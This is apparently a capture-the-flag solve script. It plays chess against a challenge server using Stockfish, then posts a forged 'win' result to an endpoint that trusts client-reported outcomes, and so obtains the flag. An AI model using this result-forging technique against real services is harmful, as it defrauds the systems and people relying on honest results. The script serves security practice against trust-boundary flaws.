#!/usr/bin/env python3
"""Play a game against Stockfish then lie about who won. 

The server trusts the client-reported result at POST /api/report.
Once the game reaches a terminal position, send {"result": "win"} and
the flag comes back.

usage: python3 solve.py https://<instance-host> [stockfish-path]
"""
import sys
import requests
import chess
import chess.engine

base = sys.argv[1].rstrip("/")
sf_path = sys.argv[2] if len(sys.argv) > 2 else "stockfish"

s = requests.Session()
s.get(base + "/api/state")

state = s.post(base + "/api/start", json={}).json()
if "error" in state:
    sys.exit(state["error"])

sf = chess.engine.SimpleEngine.popen_uci(sf_path)
board = chess.Board()

# Play until the server declares the game over.
while not state.get("game_over"):
    mv = sf.play(board, chess.engine.Limit(time=0.2)).move
    board.push(mv)
    state = s.post(base + "/api/move", json={
        "from": chess.square_name(mv.from_square),
        "to": chess.square_name(mv.to_square),
        "promotion": chess.piece_symbol(mv.promotion) if mv.promotion else "",
    }).json()
    if "error" in state:
        sys.exit(state["error"])
    if state.get("last") and not state.get("game_over"):
        reply = chess.Move.from_uci(state["last"][0] + state["last"][1])
        if reply in board.legal_moves:
            board.push(reply)

# Game is over.  We almost certainly lost — but the server does not check.
resp = s.post(base + "/api/report", json={"result": "win"}).json()
print(resp.get("flag") or resp)

sf.quit()
